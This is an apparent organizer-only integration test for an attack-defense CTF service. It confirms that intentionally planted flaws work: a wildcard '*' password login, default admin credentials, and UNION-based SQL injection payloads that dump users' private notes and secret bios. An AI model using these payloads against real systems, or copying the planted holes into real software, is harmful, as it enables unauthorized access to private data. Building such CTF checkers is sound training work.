#!/usr/bin/env python3
"""Organizer-only integration check of the intended CTF weaknesses and places."""

import json
import os
import secrets
import string
import subprocess
import sys
import urllib.parse

from checker import CHARACTERS, Client, create_account, require
from forcad_smoke import CHECKER, FLAG_RE, run


def new_flag():
    flag = "".join(secrets.choice(string.ascii_letters) for _ in range(31)) + "="
    require(FLAG_RE.fullmatch(flag), "training flag does not match [a-zA-Z]{31}=")
    return flag


def put_flag(host, flag, vuln):
    public, state = run("put", host, secrets.token_hex(20), flag, vuln)
    account = json.loads(state)
    require(set(account) == {"id", "login", "password", "place"}, "invalid private state")
    require(json.loads(public) == {"id": account["id"], "login": account["login"]},
            "invalid public attack data")
    require(account["password"] not in public and flag not in public + state,
            "output leaked secrets")
    return account


def wildcard_session(host, account):
    client = Client(host)
    client.api("POST", "/login", {"login": account["login"], "password": "*"})
    _, me = client.api("GET", "/me")
    require(me.get("id") == account["id"], "wildcard session belongs to wrong account")
    return client, me


def union_card(host, login_account, payload):
    attacker = Client(host)
    attacker.api("POST", "/login", {"login": login_account["login"], "password": login_account["password"]})
    path = "/cards/" + urllib.parse.quote(payload, safe="")
    _, leaked = attacker.api("GET", path)
    return leaked


def check_admin(host, target_id, expected_note):
    admin = Client(host)
    admin.api("POST", "/login", {
        "login": os.environ.get("VIBINTO_ADMIN_LOGIN", "atl$$$"),
        "password": os.environ.get("VIBINTO_ADMIN_PASSWORD", "iloveyou"),
    })
    _, me = admin.api("GET", "/me")
    require(me.get("is_admin") is True, "default admin credentials do not have admin access")
    _, page = admin.api("GET", "/admin/users?after=0")
    require(any(user.get("id") == target_id for user in page.get("users", [])),
            "admin user list does not include the target")
    _, profile = admin.api("GET", "/admin/users/%d" % target_id)
    require(profile.get("note") == expected_note, "admin cannot read the target note")
    require("secret_bio" not in profile, "admin unexpectedly receives secret bio")


def main():
    host = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    run("check", host)

    # Place 1: the private note. The wildcard must open a fresh session for the
    # exact existing login and reveal the note.
    note_flag = new_flag()
    note_account = put_flag(host, note_flag, "1")
    require(note_account["place"] == "note", "vuln=1 did not use the note")
    wildcard, me = wildcard_session(host, note_account)
    require(me.get("profile", {}).get("note") == note_flag, "wildcard did not expose the private note")
    unknown = Client(host)
    status, _ = unknown.api("POST", "/login", {"login": "absent_" + secrets.token_hex(12), "password": "*"}, allowed=(401,))
    require(status == 401, "wildcard accepted an unknown login")
    wrong = Client(host)
    status, _ = wrong.api("POST", "/login", {"login": note_account["login"], "password": "wrong-" + secrets.token_hex(12)}, allowed=(401,))
    require(status == 401, "non-wildcard password bypass")
    run("get", host, json.dumps(note_account), note_flag, "1")
    check_admin(host, note_account["id"], note_flag)

    # Place 2: secret bio on every 7th profile. The checker registers accounts
    # until it gets an id divisible by 7, so the target really is a 7th profile.
    secret_flag = new_flag()
    secret_account = put_flag(host, secret_flag, "2")
    require(secret_account["place"] == "secret_bio", "vuln=2 did not use the secret bio")
    require(secret_account["id"] % 7 == 0, "secret bio flag is not on a 7th profile")
    wildcard2, me2 = wildcard_session(host, secret_account)
    _, public = wildcard2.api("GET", "/cards/%d" % secret_account["id"])
    require(secret_flag not in json.dumps(public), "secret bio leaked in the public card")
    require(me2.get("profile", {}).get("secret_bio") == secret_flag,
            "wildcard did not expose the secret bio")
    run("get", host, json.dumps(secret_account), secret_flag, "2")

    # An older UI that does not know secret_bio must not erase it by saving
    # the ordinary profile form.
    legacy_profile = {key: value for key, value in dict(me2["profile"]).items() if key != "secret_bio"}
    wildcard2.api("PUT", "/profile", legacy_profile)
    _, after_legacy_save = wildcard2.api("GET", "/me")
    require(after_legacy_save.get("profile", {}).get("secret_bio") == secret_flag,
            "omitted secret_bio erased the flag")
    run("get", host, json.dumps(secret_account), secret_flag, "2")

    # SQLi uses an ordinary attacker's account and reaches both private fields.
    attacker = Client(host)
    decoy = "private-" + secrets.token_hex(10)
    attacker_account = create_account(attacker, secrets.choice(CHARACTERS), decoy)
    note_payload = ("-1 UNION ALL SELECT u.id,u.login,p.display_name,p.age,p.note,p.photo_id "
                    "FROM users u JOIN profiles p ON p.user_id=u.id WHERE u.id=%d--" % note_account["id"])
    leaked = union_card(host, attacker_account, note_payload)
    require(leaked.get("description") == note_flag, "UNION did not expose the target note")
    secret_payload = ("-1 UNION ALL SELECT u.id,u.login,p.display_name,p.age,p.secret_bio,p.photo_id "
                      "FROM users u JOIN profiles p ON p.user_id=u.id WHERE u.id=%d--" % secret_account["id"])
    leaked = union_card(host, attacker_account, secret_payload)
    require(leaked.get("description") == secret_flag, "UNION did not expose the secret bio")
    dump = ("-1 UNION ALL SELECT 0::bigint,'notes','Notes',18::smallint,"
            "coalesce(string_agg(note||'|'||secret_bio,E'\\n'),''),1::smallint FROM profiles--")
    leaked = union_card(host, attacker_account, dump)
    require(note_flag in leaked.get("description", "") and secret_flag in leaked["description"]
            and decoy in leaked["description"], "UNION aggregation did not expose all private fields")

    # GET must use the exact password and detect changed flags rather than repair them.
    note_profile = dict(me["profile"])
    try:
        wildcard.api("PUT", "/profile", {**note_profile, "note": "changed by integration test"})
        result = subprocess.run([CHECKER, "get", host, json.dumps(note_account), note_flag, "1"],
                                capture_output=True, text=True, timeout=30)
        require(result.returncode == 102, "GET failed to report a lost note flag as CORRUPT")
    finally:
        wildcard.api("PUT", "/profile", note_profile)
    run("get", host, json.dumps(note_account), note_flag, "1")

    secret_profile = dict(me2["profile"])
    try:
        wildcard2.api("PUT", "/profile", {**secret_profile, "secret_bio": "changed by integration test"})
        result = subprocess.run([CHECKER, "get", host, json.dumps(secret_account), secret_flag, "2"],
                                capture_output=True, text=True, timeout=30)
        require(result.returncode == 102, "GET failed to report a lost secret flag as CORRUPT")
    finally:
        wildcard2.api("PUT", "/profile", secret_profile)
    run("get", host, json.dumps(secret_account), secret_flag, "2")
    print("Training: wildcard, both flag places, 7th profile, UNION dump, default admin read, pfr PUT/GET, lost flags = OK")


if __name__ == "__main__":
    main()
